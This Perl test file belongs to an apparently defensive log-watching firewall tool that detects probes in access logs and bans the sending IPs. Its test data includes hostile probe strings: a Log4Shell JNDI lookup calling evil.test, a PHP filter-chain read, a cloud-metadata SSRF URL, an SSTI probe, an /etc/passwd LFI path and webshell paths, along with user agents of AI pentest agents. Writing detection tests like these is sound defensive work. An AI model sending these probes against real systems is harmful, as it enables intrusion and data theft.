#!/usr/bin/env perl
use strict;
use warnings;
use FindBin qw($RealBin);
use lib "$RealBin/../lib";
use File::Temp qw(tempdir);
use File::Spec ();
use File::Path qw(make_path);
use JSON::PP ();
use Test::More;

use TrapGuard::Config ();
use TrapGuard::IP ();
use TrapGuard::LogParser ();
use TrapGuard::RuleEngine ();
use TrapGuard::Firewall ();
use TrapGuard::Daemon ();
use TrapGuard::MasterClient ();

my $tmp = tempdir(CLEANUP => 1);

# ---------------------------------------------------------------------------
# 1. Hardened URL Normalization Evasion Resistance (Tomcat ;param, NUL, triple-encode)
# ---------------------------------------------------------------------------
my ($n1, $b1) = TrapGuard::RuleEngine::normalize_url_path('/app;jsessionid=xyz/.env;foo=bar');
is($n1, '/app/.env', 'Tomcat/Spring semicolon path parameters stripped cleanly');
is($b1, '.env',      'basename extracted after semicolon stripping');

my ($n2) = TrapGuard::RuleEngine::normalize_url_path('/%25252e%252565nv');
is($n2, '/.env', 'triple percent-encoded /.env decoded cleanly');

my ($n3) = TrapGuard::RuleEngine::normalize_url_path('/passwords.txt%00');
is($n3, '/passwords.txt', 'NUL byte evasion stripped cleanly');

# ---------------------------------------------------------------------------
# 2. Expanded 260+ Ruleset & Static Auditor (zero false positives)
# ---------------------------------------------------------------------------
my $rules_path = File::Spec->catfile($RealBin, '..', 'config', 'rules.conf');
my $rules_txt  = TrapGuard::Config::read_text_file($rules_path);
my $audit = TrapGuard::RuleEngine::audit_rules($rules_txt, 1);
ok($audit->{valid}, 'shipped v2.0 rules.conf passes validation');
ok($audit->{rule_count} >= 240, "shipped v2.0 rules.conf has >= 240 curated rules (got $audit->{rule_count})");
is(scalar(@{$audit->{warnings}}), 0, 'shipped rules.conf has 0 duplicates and 0 false-positive warnings');

my $bad_audit = TrapGuard::RuleEngine::audit_rules("passwords.txt\npasswords.txt\n/about-us\n", 1);
ok(scalar(@{$bad_audit->{warnings}}) >= 2, 'audit_rules flags both duplicate rules and benign URL false-positive risks');

my $eng = TrapGuard::RuleEngine->new(case_insensitive => 1, rules_file => $rules_path);
for my $case (
    ['/_ignition/execute-solution',                                  '',             'Laravel Ignition RCE'],
    ['/@fs/etc/passwd',                                              '',             'Vite CVE-2025-30208 LFI'],
    ['/actuator/heapdump',                                           '',             'Spring Boot heapdump'],
    ['/wp-content/uploads/wso.php',                                  '',             'PHP webshell wso.php'],
    ['/uploads/c99.php',                                             '',             'PHP webshell c99.php'],
    ['/items?q=${jndi:ldap://evil.test/a}',                          '',             'Log4Shell JNDI query'],
    ['/index.php?p=php://filter/convert.base64-encode/resource=db',  '',             'PHP filter chain query'],
    ['/proxy?url=http://169.254.169.254/latest/meta-data/',          '',             'Cloud metadata SSRF query'],
    ['/search?q={{7*7}}',                                            '',             'SSTI probe query'],
    ['/home',                                                        'HexStrike/2.0','AI agent HexStrike UA'],
    ['/home',                                                        'PentestGPT',   'AI agent PentestGPT UA'],
) {
    ok(defined $eng->match($case->[0], 'example.com', $case->[1]), "v2.0 rules catch $case->[2]");
}

# Benign checks (zero false positives)
for my $safe (
    ['/', 'Mozilla/5.0'],
    ['/wp-login.php', 'Mozilla/5.0'],
    ['/blog/2026/how-to-secure-nginx', 'Mozilla/5.0 (compatible; Googlebot/2.1)'],
    ['/api/v1/products?page=3&sort=asc', 'Mozilla/5.0'],
) {
    ok(!defined $eng->match($safe->[0], 'example.com', $safe->[1]), "benign URL '$safe->[0]' not falsely matched");
}

# ---------------------------------------------------------------------------
# 3. Native JSON Access Log Parsing (NGINX JSON, Caddy JSON, Traefik JSON)
# ---------------------------------------------------------------------------
my $nginx_json = '{"remote_addr":"185.220.101.44","host":"shop.example.com","request":"GET /.env.prod HTTP/1.1","status":404,"http_user_agent":"artex-enrich/1.0"}';
my $p_ng = TrapGuard::LogParser::parse_line($nginx_json, '/var/log/nginx/access.json');
is($p_ng->{ip},         '185.220.101.44',   'NGINX JSON IP parsed');
is($p_ng->{target},     '/.env.prod',       'NGINX JSON target parsed');
is($p_ng->{domain},     'shop.example.com', 'NGINX JSON host parsed');
is($p_ng->{user_agent}, 'artex-enrich/1.0', 'NGINX JSON User-Agent parsed');

my $caddy_json = '{"ts":1764600000,"request":{"remote_ip":"91.240.118.17","method":"GET","host":"api.example.org","uri":"/backup.zip","headers":{"User-Agent":["nuclei/3.2"]}},"status":404}';
my $p_cd = TrapGuard::LogParser::parse_line($caddy_json, '/var/log/caddy/access.log');
is($p_cd->{ip},         '91.240.118.17',   'Caddy JSON remote_ip parsed');
is($p_cd->{target},     '/backup.zip',     'Caddy JSON uri parsed');
is($p_cd->{user_agent}, 'nuclei/3.2',      'Caddy JSON User-Agent array parsed');

my $traefik_json = '{"ClientHost":"45.148.10.92","RequestHost":"app.example.net","RequestMethod":"POST","RequestPath":"/_ignition/execute-solution","DownstreamStatus":404,"request_User-Agent":"ffuf/2.1"}';
my $p_tr = TrapGuard::LogParser::parse_line($traefik_json, '/var/log/traefik/access.log');
is($p_tr->{ip},     '45.148.10.92',               'Traefik JSON ClientHost parsed');
is($p_tr->{method}, 'POST',                       'Traefik JSON RequestMethod parsed');
is($p_tr->{target}, '/_ignition/execute-solution','Traefik JSON RequestPath parsed');

# ---------------------------------------------------------------------------
# 4. Local Search-Crawler & Public DNS Protection (IP.pm)
# ---------------------------------------------------------------------------
my $guard = TrapGuard::IP->new(server_ip_files => []);
for my $safe_ip (qw(66.249.66.1 157.55.39.10 1.1.1.1 8.8.8.8 9.9.9.9)) {
    my ($prot, $why) = $guard->is_protected($safe_ip);
    ok($prot, "IP $safe_ip is locally protected ($why)");
}

# ---------------------------------------------------------------------------
# 5. Native nftables Kernel Hash-Set Driver (Mock nft binary)
# ---------------------------------------------------------------------------
my $mock_nft  = File::Spec->catfile($tmp, 'mock-nft');
my $nft_log   = File::Spec->catfile($tmp, 'nft.calls');
_write($mock_nft, "#!/bin/sh\necho \"\$*\" >> \"$nft_log\"\nexit 0\n");
chmod 0755, $mock_nft;

my $fw_nft = TrapGuard::Firewall->new(
    driver       => 'nftables',
    config       => { driver => 'nftables', ban_mode => 'temporary', temp_ban_ttl => 3600, dry_run => 0, cooldown_sec => 0 },
    data_dir     => $tmp,
    history_file => File::Spec->catfile($tmp, 'nft_blocks.jsonl'),
);
$fw_nft->{nft_bin} = $mock_nft;

my $nb4 = $fw_nft->ban_ip(ip => '185.220.101.77', path => '/.env', domain => 'a.com', rule => '.env');
ok($nb4->{ok} && $nb4->{status} eq 'blocked', 'nftables temporary IPv4 ban succeeded');
my $nb6 = $fw_nft->ban_ip(ip => '2001:db8:99::5', path => '/.env', domain => 'a.com', rule => '.env', ban_mode_override => 'permanent');
ok($nb6->{ok} && $nb6->{action} eq 'permanent', 'nftables permanent IPv6 ban with ban_mode_override succeeded');
my $nu4 = $fw_nft->unban_ip('185.220.101.77');
ok($nu4->{ok}, 'nftables unban_ip succeeded');

my $nft_calls = TrapGuard::Config::read_text_file($nft_log);
like($nft_calls, qr/add element inet trapguard blocked_v4 \{ 185\.220\.101\.77 timeout 3600s \}/, 'nftables used native timeout on temporary IPv4 set');
like($nft_calls, qr/add element inet trapguard blocked_v6 \{ 2001:db8:99::5 \}/, 'nftables used permanent IPv6 set');
like($nft_calls, qr/delete element inet trapguard blocked_v4 \{ 185\.220\.101\.77 \}/, 'nftables unban deleted element cleanly');

# ---------------------------------------------------------------------------
# 6. Progressive Ban Escalation (temporary -> permanent on 3rd offense)
# ---------------------------------------------------------------------------
my $esc_etc  = File::Spec->catdir($tmp, 'esc_etc');
my $esc_data = File::Spec->catdir($tmp, 'esc_data');
my $esc_log  = File::Spec->catdir($tmp, 'esc_log');
make_path($esc_etc, $esc_data, $esc_log);
my $ecfg = TrapGuard::Config::defaults();
$ecfg->{driver}                 = 'nftables';
$ecfg->{dry_run}                = JSON::PP::false;
$ecfg->{ban_mode}               = 'temporary';
$ecfg->{cooldown_sec}           = 0;
$ecfg->{progressive_escalation} = JSON::PP::true;
$ecfg->{escalation_threshold}   = 3;
$ecfg->{watch_dirs}             = [];
$ecfg->{watch_files}            = [];
TrapGuard::Config::save_config($ecfg, File::Spec->catfile($esc_etc, 'config.json'));
_write(File::Spec->catfile($esc_etc, 'rules.conf'),      ".env\n");
_write(File::Spec->catfile($esc_etc, 'allowlist.conf'),  "");
_write(File::Spec->catfile($esc_etc, 'exclusions.conf'), "");

my $ed = TrapGuard::Daemon->new(paths => {
    config_file       => File::Spec->catfile($esc_etc,  'config.json'),
    rules_file        => File::Spec->catfile($esc_etc,  'rules.conf'),
    allowlist_file    => File::Spec->catfile($esc_etc,  'allowlist.conf'),
    exclusions_file   => File::Spec->catfile($esc_etc,  'exclusions.conf'),
    data_dir          => $esc_data,
    history_file      => File::Spec->catfile($esc_data, 'blocks.jsonl'),
    status_file       => File::Spec->catfile($esc_data, 'status.json'),
    pid_file          => File::Spec->catfile($esc_data, 'tg.pid'),
    cloudflare_file   => File::Spec->catfile($esc_data, 'cf.conf'),
    master_queue_file => File::Spec->catfile($esc_data, 'q.jsonl'),
    master_rules_file => File::Spec->catfile($esc_data, 'mr.conf'),
    master_meta_file  => File::Spec->catfile($esc_data, 'mm.json'),
    log_file          => File::Spec->catfile($esc_log,  'tg.log'),
});
$ed->load_all();
$ed->{fw}{nft_bin} = $mock_nft;

my $hit_line = '193.32.162.88 - - [01/Dec/2026:12:00:00 +0000] "GET /.env HTTP/1.1" 404 120 "-" "curl/8.0"';
my $r1 = $ed->process_line($hit_line, 'a.com');
my $r2 = $ed->process_line($hit_line, 'a.com');
my $r3 = $ed->process_line($hit_line, 'a.com');
is($r1->{action}, 'temporary', 'offense #1 gets temporary ban');
is($r2->{action}, 'temporary', 'offense #2 gets temporary ban');
is($r3->{action}, 'permanent', 'offense #3 auto-escalated to PERMANENT ban');

# ---------------------------------------------------------------------------
# 7. MasterClient::sync_blocklist validation & CLI power commands
# ---------------------------------------------------------------------------
my $mc = TrapGuard::MasterClient->new(config => { master_url => 'https://trapguardfirewall.com' });
my ($bok, $bips) = $mc->sync_blocklist(fetcher => sub { return (1, "# header\n185.220.101.44\nnot-an-ip\n2001:db8::5\n185.220.101.44\n", 'OK'); });
ok($bok, 'sync_blocklist succeeded on valid feed');
is_deeply($bips, ['185.220.101.44', '2001:db8::5'], 'sync_blocklist deduplicated & validated IPv4 + IPv6');

my ($bad_bok) = $mc->sync_blocklist(fetcher => sub { return (1, '<html>502 Bad Gateway</html>', 'OK'); });
ok(!$bad_bok, 'sync_blocklist rejected HTML error page');

# CLI report + export-blocks
{
    local $ENV{TRAPGUARD_CONFIG_DIR} = $esc_etc;
    local $ENV{TRAPGUARD_DATA_DIR}   = $esc_data;
    local $ENV{TRAPGUARD_LOG_DIR}    = $esc_log;
    my $ctl = File::Spec->catfile($RealBin, '..', 'bin', 'trapguard-ctl');
    my $rep = `$^X "$ctl" report`;
    like($rep, qr/TrapGuard Executive Security Report/, 'trapguard-ctl report renders executive summary');
    like($rep, qr/193\.32\.162\.88/,                    'trapguard-ctl report lists top attacker');

    my $exp_nft = `$^X "$ctl" export-blocks --format nftables`;
    like($exp_nft, qr/add element inet trapguard blocked_v4 \{ 193\.32\.162\.88 \}/, 'export-blocks --format nftables works');

    my $exp_csv = `$^X "$ctl" export-blocks --format csv`;
    like($exp_csv, qr/iso_time,ip,action,driver/, 'export-blocks --format csv renders CSV header');
}

done_testing();

sub _write {
    my ($p, $c) = @_;
    open my $fh, '>', $p or die "Cannot write $p: $!";
    print {$fh} $c;
    close $fh;
}
